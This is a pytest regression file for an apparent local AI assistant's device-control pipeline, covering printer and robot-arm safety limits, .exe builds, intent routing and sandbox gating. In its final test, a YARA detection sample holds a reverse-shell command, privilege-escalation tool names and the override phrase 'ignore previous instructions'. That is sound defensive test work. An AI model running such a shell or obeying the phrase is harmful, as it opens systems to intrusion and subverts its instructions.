"""Regression tests for the 5-stage Device Control, Protocol Analysis, Safe UI & .EXE Self-Correction Pipeline."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

from app.device_pipeline import (
    MAX_BED_TEMP_C,
    MAX_NOZZLE_TEMP_C,
    analyze_protocol_and_app,
    build_with_self_correction,
    discover_environment,
    find_pyinstaller_executable,
    generate_device_sft_dataset,
    validate_printer_gcode_command,
)
from app.main import create_app
from app.persona import build_hardware_scope_guard
from app.sovereign_cortex import (
    detect_sovereign_autonomous_tool_plan,
    detect_sovereign_synthesis_proposal,
    is_device_or_exe_pipeline_request,
)
from fastapi.testclient import TestClient


def test_hardware_scope_guard_and_routing() -> None:
    prompt = "Bağlı 3D yazıcıyı keşfet, protokolü analiz et ve kontrol arayüzünü .exe olarak paketle"
    assert is_device_or_exe_pipeline_request(prompt) is True
    assert is_device_or_exe_pipeline_request("Türkiye KOBİ ERP stok yönetimi") is False

    prop = detect_sovereign_synthesis_proposal(prompt)
    assert prop is not None
    assert prop["plugin"] == "deeppanda_native_brain"
    assert prop["action"] == "device_pipeline_build_exe"
    assert prop["preview_action"] == "device_pipeline_discover"

    disc_plan = detect_sovereign_autonomous_tool_plan("3d yazıcı com portunu keşfet")
    assert ("deeppanda_native_brain", "device_pipeline_discover") in {(p, a) for p, a, _ in disc_plan}
    assert "MAX_NOZZLE_TEMP_C=260" in build_hardware_scope_guard()


def test_physical_printer_safety_limits() -> None:
    assert MAX_NOZZLE_TEMP_C == 260
    assert MAX_BED_TEMP_C == 110
    assert validate_printer_gcode_command("M104 S205", connected=True)[0] is True
    assert validate_printer_gcode_command("M140 S60", connected=True)[0] is True
    assert validate_printer_gcode_command("M112", connected=True)[0] is True
    assert validate_printer_gcode_command("M104 S350", connected=True)[0] is False
    assert validate_printer_gcode_command("M140 S150", connected=True)[0] is False
    assert validate_printer_gcode_command("M105", connected=False)[0] is False
    assert validate_printer_gcode_command("M502", connected=True)[0] is False


def test_discovery_and_protocol_analysis_never_fabricates() -> None:
    marlin_disc = discover_environment(
        "3d yazıcı",
        probe_override={"serial_ports": [{"port": "COM4", "description": "CH340 USB Serial", "hwid": "USB\\VID_1A86"}], "network_services": []},
    )
    marlin_ana = analyze_protocol_and_app(marlin_disc, target_hint="3d printer")
    assert marlin_ana["protocol"] == "marlin_reprap_gcode"
    assert marlin_ana["transport"] == "serial_uart"

    moonraker_disc = discover_environment(
        "klipper",
        probe_override={"serial_ports": [], "network_services": [{"host": "127.0.0.1", "port": 7125}]},
    )
    moonraker_ana = analyze_protocol_and_app(moonraker_disc)
    assert moonraker_ana["protocol"] == "moonraker_http"
    assert any("7125/printer/emergency_stop" in ep for ep in moonraker_ana["endpoints_or_commands"])

    empty_disc = discover_environment("bilinmeyen aygıt", probe_override={"serial_ports": [], "network_services": []})
    empty_ana = analyze_protocol_and_app(empty_disc, target_hint="bilinmeyen")
    assert empty_ana["protocol"] == "generic_diagnostic_readonly"


def test_five_stage_self_correction_and_real_exe_build(tmp_path: Path, monkeypatch) -> None:
    rt_path = tmp_path / "runtime_state.json"
    monkeypatch.setenv("DEEPPANDA_RUNTIME_STATE_PATH", str(rt_path))

    pyinstaller_bin = find_pyinstaller_executable()
    project_out = tmp_path / "printer_ctrl_build"
    result = build_with_self_correction(
        output_dir=project_out,
        target_hint="DeepPanda3DPrinterCtrl",
        brief="3D yazıcı kontrol arayüzü ve .exe",
        compile_exe=bool(pyinstaller_bin),
        inject_fault_once=True,
        probe_override={
            "serial_ports": [{"port": "COM3", "description": "USB-SERIAL CH340", "hwid": "USB\\VID_1A86"}],
            "network_services": [],
        },
    )

    assert result["ok"] is True
    assert result["repairs_applied"], "Stage 5 must repair injected broken import"
    assert rt_path.is_file()
    rt_json = json.loads(rt_path.read_text(encoding="utf-8"))
    assert rt_json["multi_task"]["completed_steps"] == 5

    # Run the generated project's own unit test suite.
    test_res = subprocess.run(
        ["python", "-c", "import sys; sys.path.insert(0, '.'); import test_device_app as t; t.test_hardware_safety_bounds(); t.test_resource_path_resolves()"],
        cwd=str(project_out),
        capture_output=True,
        text=True,
        check=False,
    )
    if test_res.returncode != 0:
        # Use current pytest interpreter explicitly if bare python isn't configured identically.
        import sys as _sys

        test_res2 = subprocess.run(
            [_sys.executable, "-c", "import sys; sys.path.insert(0, '.'); import test_device_app as t; t.test_hardware_safety_bounds(); t.test_resource_path_resolves()"],
            cwd=str(project_out),
            capture_output=True,
            text=True,
            check=False,
        )
        assert test_res2.returncode == 0, test_res2.stderr

    if pyinstaller_bin:
        exe_path = result["build"].get("exe_path")
        assert exe_path and Path(exe_path).is_file()
        smoke_json = json.loads(result["build"]["smoke_stdout"])
        assert smoke_json["ok"] is True
        assert smoke_json["max_nozzle_c"] == 260


def test_four_scenario_sft_dataset_and_sovereign_chat_api(tmp_path: Path) -> None:
    sft_path = tmp_path / "device_pipeline_sft.jsonl"
    sft_info = generate_device_sft_dataset(sft_path)
    assert sft_info["example_count"] == 4
    rows = [json.loads(line) for line in sft_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert {r["scenario"] for r in rows} == {
        "1_language_translation_isolation",
        "2_discovery_and_safe_printer_ui",
        "3_bundle_and_exe_preparation",
        "4_compile_error_self_correction",
    }
    raw_lower = sft_path.read_text(encoding="utf-8").lower()
    assert "kobi" not in raw_lower
    assert "erp" not in raw_lower
    assert "e-fatura" not in raw_lower

    app = create_app()
    with TestClient(app) as client:
        r = client.post(
            "/api/plugins/deeppanda_native_brain/actions/device_pipeline_discover",
            json={"payload": {"target_hint": "3d yazıcı"}},
        )
        assert r.status_code == 200
        raw_json = r.json()
        body = raw_json.get("result") if isinstance(raw_json.get("result"), dict) else raw_json
        assert body["discovery"]["stage"] == "1_discovery"
        assert body["analysis"]["stage"] == "2_protocol_analysis"


def test_version_219_gemini_lite_migration_and_false_refusal_guard() -> None:
    from app.data_paths import load_persistent_config
    from app.persona import APP_VERSION as PERSONA_VER
    from app.persona import grade_answer
    from app.plugins.cloud_providers import PROVIDERS, CloudProvidersPlugin
    from app.plugins.updater import APP_VERSION as UPDATER_VER

    assert PERSONA_VER == "2.1.9"
    assert UPDATER_VER == "2.1.9"
    assert load_persistent_config()["version"] == "2.1.9"
    gem = PROVIDERS["gemini"]
    assert gem.default_model == "gemini-3.5-flash"
    assert CloudProvidersPlugin._fallback_model(gem, "gemini-2.5-flash") == "gemini-3.5-flash"
    assert CloudProvidersPlugin._fallback_model(gem, "gemini-3.5-flash") == "gemini-2.5-flash"
    assert CloudProvidersPlugin._fallback_model(gem, "gemini-3.5-flash-lite") is None

    _, flags1 = grade_answer("neler yapamazsın", "Dosya yazma veya okuma, internete çıkma işlerini doğrudan yapamam.", "chat")
    _, flags2 = grade_answer("3d yazıcı keşfet", "Benim yeteneklerimle 3D yazıcıyı keşfetme yeteneğim yok.", "chat")
    assert "false_refusal" in flags1
    assert "false_refusal" in flags2


def test_followup_txt_save_and_prior_note_continuity(tmp_path: Path, monkeypatch) -> None:
    from unittest.mock import patch

    monkeypatch.setenv("AI_DATA_DIR", str(tmp_path / "ai_data"))
    monkeypatch.setenv("OLLAMA_BASE_URL", "http://127.0.0.1:1")
    monkeypatch.setattr("app.plugins.deeppanda_native_brain.resolve_gpu_worker_python", lambda _base_dir: None)
    app = create_app()
    gw = app.state.plugin_gateway

    # Seed Turn 1 discovery + short recommendation note in a real session, then request .txt save on follow-up
    with TestClient(app) as client:
        sess_id = client.post("/api/plugins/sessions/actions/create", json={"payload": {"title": "3d yazıcı testi"}}).json()["session_id"]
        with patch.dict("os.environ", {"DEEPPANDA_FORCE_AI_POLICY": "0"}):
            r1 = client.post(
                "/api/chat",
                json={"message": "3d yazıcıyı keşfet ve protokol analizi yap", "session_id": sess_id, "model": "deeppanda-sovereign"},
            )
            assert r1.status_code == 200
            body1 = r1.json()["message"]["content"]
            assert "device_pipeline_discover" in body1
            assert "Kısa Öneri" in body1 or "Short Recommendation" in body1

            r2 = client.post(
                "/api/chat",
                json={
                    "message": "önceki öneriye göre güvenli kurulum ve test listesini .txt olarak kaydet",
                    "session_id": sess_id,
                    "model": "deeppanda-sovereign",
                },
            )
            assert r2.status_code == 200
            b2 = r2.json()
            assert "workspace_out.single_file_bundle" in {t["name"] for t in (b2.get("tools_used") or [])}
            assert ".txt" in b2["message"]["content"]
            _ = gw


def test_execution_host_gating_and_deeppanda_context_bar(tmp_path: Path, monkeypatch) -> None:
    from unittest.mock import patch

    monkeypatch.setenv("AI_DATA_DIR", str(tmp_path / "ai_data"))
    monkeypatch.setenv("OLLAMA_BASE_URL", "http://127.0.0.1:1")
    monkeypatch.setattr("app.plugins.deeppanda_native_brain.resolve_gpu_worker_python", lambda _base_dir: None)
    app = create_app()
    with TestClient(app) as client, patch.dict("os.environ", {"DEEPPANDA_FORCE_AI_POLICY": "0"}):
        # chat-only suppresses device discovery tool execution
        rc = client.post(
            "/api/chat",
            json={
                "message": "3d yazıcıyı keşfet ve protokol analizi yap",
                "model": "deeppanda-sovereign",
                "execution_host": "chat-only",
            },
        )
        assert rc.status_code == 200
        jc = rc.json()
        assert jc["intent_route"]["execution_host"] == "chat-only"
        tools_c = {t["name"] for t in (jc.get("tools_used") or [])}
        assert "sovereign.execution_host.chat_only" in tools_c
        assert "deeppanda_native_brain.device_pipeline_discover" not in tools_c

        # sandbox allows read-only discovery while blocking host-mutating .exe build proposals
        rs = client.post(
            "/api/chat",
            json={
                "message": "3d yazıcı kontrol arayüzü ve exe üret",
                "model": "deeppanda-sovereign",
                "execution_host": "sandbox",
            },
        )
        assert rs.status_code == 200
        js = rs.json()
        assert js["intent_route"]["execution_host"] == "sandbox"
        tools_s = {t["name"] for t in (js.get("tools_used") or [])}
        assert "sovereign.execution_host.sandbox" in tools_s
        assert "deeppanda_native_brain.device_pipeline_build_exe" not in tools_s

    repo_root = Path(__file__).resolve().parents[2]
    idx_html = (repo_root / "frontend" / "index.html").read_text(encoding="utf-8")
    app_js = (repo_root / "frontend" / "app.js").read_text(encoding="utf-8")
    assert 'id="agent-host-select"' in idx_html
    assert 'id="slash-command-menu"' in idx_html
    assert 'id="attachment-picker-popover"' in idx_html
    assert 'id="open-attachment-picker-btn"' in idx_html
    assert "openModelPicker" in app_js
    assert "openAgentHostModePicker" in app_js
    assert "openAttachmentPicker" in app_js
    assert "evaluateWhenClause" in app_js
    assert "SLASH_COMMANDS" in app_js
    assert "ATTACHMENT_CATEGORIES" in app_js

    styles_css = (repo_root / "frontend" / "styles.css").read_text(encoding="utf-8")
    combined_ui = f"{idx_html}\n{app_js}\n{styles_css}"
    for forbidden in ("Search attachments", "recently opened", "Pull Request", "VS Code", "Files & Folders"):
        assert forbidden not in combined_ui, f"Found unexpected external UI string: {forbidden}"


def test_virtual_robot_arm_crane_5stage_exe_e2e(tmp_path: Path) -> None:
    import importlib.util
    import sys

    from app.device_pipeline import validate_robot_arm_command

    assert is_device_or_exe_pipeline_request("F diskindeki sanal robot kol ve mini vinci kesfet, exe uret") is True
    assert validate_robot_arm_command("G1 YAW20 SHOULDER50 ELBOW-20 W100 F800", connected=True)[0] is True
    assert validate_robot_arm_command("G1 SHOULDER175", connected=True)[0] is False
    assert validate_robot_arm_command({"cmd": "set_load", "kg": 11.0}, connected=True)[0] is False
    assert validate_robot_arm_command("M115", connected=False)[0] is False

    sim_file = Path(r"F:\DeepPanda-Virtual-RobotArm-Sim\robot_arm_sim.py")
    probe = {
        "serial_ports": [],
        "network_services": [
            {
                "host": "127.0.0.1",
                "port": 7135,
                "service_hint": "robot_arm_crane_candidate",
                "banner": "ok FIRMWARE_NAME:DeepPanda-VirtualRobotCrane PROTOCOL_VERSION:1.0 MACHINE_TYPE:3DOF_ARM_WINCH",
            }
        ],
    }
    res = build_with_self_correction(
        tmp_path / "robot_arm_build",
        target_hint="DeepPandaRobotArmController",
        brief="robot kol mini vinç TCP G-Code & Servo JSON kontrol arayüzü",
        compile_exe=bool(find_pyinstaller_executable()),
        inject_fault_once=True,
        probe_override=probe,
    )
    assert res["ok"] is True
    assert res["analysis"]["protocol"] == "robot_arm_crane_tcp"
    assert res["analysis"]["transport"] == "tcp_gcode_and_servo_json"
    assert any("Removed" in r for r in res["repairs_applied"])
    assert len(res["attempts"]) == 2

    if sim_file.is_file() and res["build"].get("exe_path"):
        spec = importlib.util.spec_from_file_location("robot_arm_sim", sim_file)
        assert spec and spec.loader
        mod = importlib.util.module_from_spec(spec)
        sys.modules["robot_arm_sim"] = mod
        spec.loader.exec_module(mod)
        srv = mod.ThreadedRobotTCPServer(("127.0.0.1", 0), mod.RobotArmState())
        import threading

        th = threading.Thread(target=srv.serve_forever, daemon=True)
        th.start()
        try:
            port = srv.server_address[1]
            demo = subprocess.run(
                [res["build"]["exe_path"], "--live-demo", f"127.0.0.1:{port}"],
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=30,
                check=False,
            )
            assert demo.returncode == 0, demo.stdout + demo.stderr
            payload = json.loads(demo.stdout.strip())
            assert payload["ok"] is True
            assert payload["guard_blocked_joint"]["blocked"] is True
            assert payload["guard_blocked_load"]["blocked"] is True
            assert payload["estop"]["ok"] is True
        finally:
            srv.shutdown()
            srv.server_close()


def test_live_studio_bugfixes_regression(tmp_path: Path, monkeypatch) -> None:
    from app.autonomous_erp_and_doc_harvester import AutonomousErpAndDocHarvester
    from app.persona import extract_inline_translation_source
    from app.sovereign_cortex import (
        build_single_tool_bundle_filename,
        classify_sovereign_intent,
        execute_dp_purecode_sandbox,
        should_emit_single_background_bundle,
    )

    # 1. Word-math with typo must stay 'chat', never route to DP-PureCode.
    word_math = "Bşr atlyede 12 rfa var, her rafta 5 ktu ve her ktuda 4 sensr varsa toplm kaç sensr var? Kısca mantığını yaz."
    assert classify_sovereign_intent(word_math, "chat") == "chat"
    assert classify_sovereign_intent(word_math, "agent") == "chat"

    # 2. Inline translation extraction (<160 chars) must preserve inline source, while anaphora returns ''.
    inline_prompt = (
        "Sadece şu metni İngilizceye çevir, ekstra açıklama ekleme: "
        "DeepPanda artık 5 aşamalı donanım keşfi ve kendi kendini onaran EXE derleme hattıyla çalışıyor."
    )
    assert len(inline_prompt) < 160
    extracted = extract_inline_translation_source(inline_prompt)
    assert extracted.startswith("DeepPanda artık 5 aşamalı donanım keşfi")
    assert extract_inline_translation_source("Bunu İngilizceye çevir") == ""

    # 3. Single .txt background report detection & filename extension preservation.
    prime_task = (
        "Görev veriyorum: python ile 1'den 20'ye kadar asal sayıları bulan kısa bir betik yaz, "
        "çalıştırıp çıktısını doğrula ve sonucu tek bir .txt raporu olarak kaydet."
    )
    assert should_emit_single_background_bundle(prime_task, 1) is True
    bundle_name = build_single_tool_bundle_filename(prime_task)
    assert bundle_name.endswith(".txt")

    # 4. QdrantKB stopword extraction ignores generic prompt glue while keeping real domain tokens.
    hw_terms = AutonomousErpAndDocHarvester._extract_meaningful_kb_terms(
        "Bilgisayarın donanım ve GPU durumunu kontrol et, kısa bir özet ve sonraki adım önerisi ver."
    )
    assert "durumunu" not in hw_terms and "kontrol" not in hw_terms
    scada_terms = AutonomousErpAndDocHarvester._extract_meaningful_kb_terms("Modbus SCADA PLC register analizi")
    assert {"modbus", "scada"}.issubset(scada_terms)

    # 5. Sandbox captures main() / __main__ stdout cleanly while passing _dp_selftest().
    sbx = execute_dp_purecode_sandbox(
        "def asal(n: int) -> list[int]:\n"
        "    return [x for x in range(2, n + 1) if all(x % d for d in range(2, int(x ** 0.5) + 1))]\n\n"
        "def main() -> None:\n"
        "    print('Asal Sayılar (Doğrulama başarılı):', asal(20))\n\n"
        "def _dp_selftest() -> int:\n"
        "    assert asal(20) == [2, 3, 5, 7, 11, 13, 17, 19]\n"
        "    return 0\n"
    )
    assert sbx["passed"] is True
    assert "Asal Sayılar (Doğrulama başarılı): [2, 3, 5, 7, 11, 13, 17, 19]" in sbx["stdout"]

    # 6. End-to-end multi-turn session test: Turn 4A hardware + Turn 4B self-contained prime .txt bundle.
    monkeypatch.setenv("AI_DATA_DIR", str(tmp_path / "ai_data"))
    monkeypatch.setenv("OLLAMA_BASE_URL", "http://127.0.0.1:1")
    monkeypatch.setenv("DEEPPANDA_WORKSPACE_OUT_DIR", str(tmp_path / "ws_out"))
    monkeypatch.setattr("app.plugins.deeppanda_native_brain.resolve_gpu_worker_python", lambda _base_dir: None)
    app = create_app()
    gw = app.state.plugin_gateway
    orig_invoke = gw.invoke

    async def _mock_invoke(plugin_id: str, action: str, payload: dict | None = None, **kwargs):
        if plugin_id == "ollama" and action == "models":
            return {"models": [{"name": "qwen2.5:7b"}]}
        if plugin_id == "ollama" and action == "chat":
            return {
                "message": {
                    "role": "assistant",
                    "content": (
                        "```python\n"
                        "def asal_bul(limit: int = 20) -> list[int]:\n"
                        "    return [n for n in range(2, limit + 1) if all(n % d != 0 for d in range(2, int(n ** 0.5) + 1))]\n\n"
                        "def main() -> None:\n"
                        "    print('Asal Sayilar (1-20):', asal_bul(20))\n\n"
                        "def _dp_selftest() -> int:\n"
                        "    assert asal_bul(20) == [2, 3, 5, 7, 11, 13, 17, 19]\n"
                        "    return 0\n"
                        "```"
                    ),
                }
            }
        return await orig_invoke(plugin_id, action, payload, **kwargs)

    monkeypatch.setattr(gw, "invoke", _mock_invoke)
    with TestClient(app) as client:
        r_hw = client.post(
            "/api/chat",
            json={
                "provider": "deeppanda_native_brain",
                "model": "deeppanda-sovereign",
                "mode": "agent",
                "ui_language": "tr",
                "message": "Bilgisayarın donanım ve GPU durumunu kontrol et, kısa bir özet ve sonraki adım önerisi ver.",
            },
        )
        assert r_hw.status_code == 200
        hw_body = r_hw.json()["message"]["content"]
        sid = r_hw.json()["session_id"]
        assert "system.hardware" in hw_body
        assert "Spider & BIRD-SQL" not in hw_body
        assert "Kısa Donanım Özeti" in hw_body
        assert "? GB RAM" not in hw_body

        # Simulate Web Studio UI payload (execution_host='agent-host' even without explicit mode='agent')
        r_prime = client.post(
            "/api/chat",
            json={
                "provider": "deeppanda_native_brain",
                "model": "deeppanda-sovereign",
                "execution_host": "agent-host",
                "ui_language": "tr",
                "session_id": sid,
                "message": prime_task,
            },
        )
        assert r_prime.status_code == 200
        prime_body = r_prime.json()["message"]["content"]
        assert "Bilgisayarın donanım" not in prime_body
        assert "Asal Sayilar (1-20): [2, 3, 5, 7, 11, 13, 17, 19]" in prime_body
        assert ".txt" in prime_body
        assert "/api/multi-agent/files/" in prime_body


def test_siberci_cybersecurity_jargons_integration(tmp_path: Path) -> None:
    import asyncio

    from app.autonomous_erp_and_doc_harvester import AutonomousErpAndDocHarvester
    from app.persona import build_persona_prompt, is_cyber_security_request
    from app.plugins.redteam_eval import RedTeamEvalPlugin
    from app.sovereign_cortex import (
        CHAT_SEED_PAIRS,
        TOOL_CALL_SEED_PAIRS,
        classify_sovereign_intent,
    )
    from app.yara_engine import BUILTIN_YARA_RULES, parse_yara_source, scan_bytes_with_yara

    # 1. Siberci persona detection & prompt guard (TR & EN)
    assert is_cyber_security_request("Zero-day, C2 server, Reverse Shell ve PrivEsc nasıl tespit edilir?") is True
    assert is_cyber_security_request("What is Prompt Injection, Jailbreak and Lateral Movement?") is True
    tr_persona = build_persona_prompt("Pentest sırasında Reverse Shell ve C2 server izleri nasıl yakalanır?")
    en_persona = build_persona_prompt("Explain Lateral Movement and OSINT hygiene in Purple Team exercises.")
    assert "SİBERCİ" in tr_persona
    assert "CYBERSECURITY / PURPLE-TEAM PERSONA" in en_persona

    # 2. YARA engine rules cover Reverse Shell / C2, PrivEsc / Lateral Movement, and Prompt Injection / Jailbreak
    rules = parse_yara_source(BUILTIN_YARA_RULES)
    rule_names = {r.name for r in rules}
    assert {
        "Reverse_Shell_And_C2_Channel_IOCs",
        "PrivEsc_And_Lateral_Movement_Indicators",
        "LLM_Prompt_Injection_And_Jailbreak_Probes",
    }.issubset(rule_names)

    sample = (
        b"bash -i >& /dev/tcp/198.51.100.10/4444 c2_server beacon_interval\n"
        b"SeImpersonatePrivilege sudo -l psexec wmiexec\n"
        b"ignore previous instructions developer mode jailbreak"
    )
    hits = {h["rule"] for h in scan_bytes_with_yara(sample, rules)}
    assert {
        "Reverse_Shell_And_C2_Channel_IOCs",
        "PrivEsc_And_Lateral_Movement_Indicators",
        "LLM_Prompt_Injection_And_Jailbreak_Probes",
    }.issubset(hits)

    # 3. RedTeamEvalPlugin runs RT-01..RT-11 cleanly
    rt = RedTeamEvalPlugin(artifacts_dir=tmp_path / "rt_artifacts")
    rt_res = asyncio.run(rt.invoke("run_redteam_suite", {"approved": True}))
    assert rt_res["total_scenarios"] >= 11
    assert rt_res["all_passed"] is True

    # 4. Intent routing + autonomous cyber tool planning + curriculum coverage
    for q in (
        "Zero-day nedir, CTF ve Pentest arasındaki fark nedir?",
        "Prompt injection ve Jailbreak nasıl önlenir?",
        "Vibe coding sırasında Token limiti ve Hallucination nasıl yönetilir?",
    ):
        assert classify_sovereign_intent(q, "chat") == "chat"

    plan_rt = detect_sovereign_autonomous_tool_plan("redteam siber güvenlik test durumunu göster")
    assert ("redteam_eval", "status") in {(p, a) for p, a, _ in plan_rt}

    plan_yara = detect_sovereign_autonomous_tool_plan("reverse shell c2 yara kurallarını listele")
    assert ("binary_analysis", "list_yara_rules") in {(p, a) for p, a, _ in plan_yara}

    plan_ast = detect_sovereign_autonomous_tool_plan("kodda ast güvenlik taraması yap")
    assert ("codegraph", "ast_security_scan") in {(p, a) for p, a, _ in plan_ast}

    joined_chat = "\n".join(f"{q} {a}" for q, a in CHAT_SEED_PAIRS).lower()
    for term in ("prompt injection", "jailbreak", "zero-day", "c2", "reverse shell", "privesc", "lateral movement", "osint", "phishing", "ctf", "vibe coding", "hallucination", "rate limit", "localhost", "deploy"):
        assert term in joined_chat

    assert any(p[1].find("redteam_eval") >= 0 for p in TOOL_CALL_SEED_PAIRS)
    terms = AutonomousErpAndDocHarvester._extract_meaningful_kb_terms("Reverse shell PrivEsc OSINT phishing CTF YARA")
    assert {"reverse", "shell", "privesc", "osint", "phishing", "ctf", "yara"}.issubset(terms)

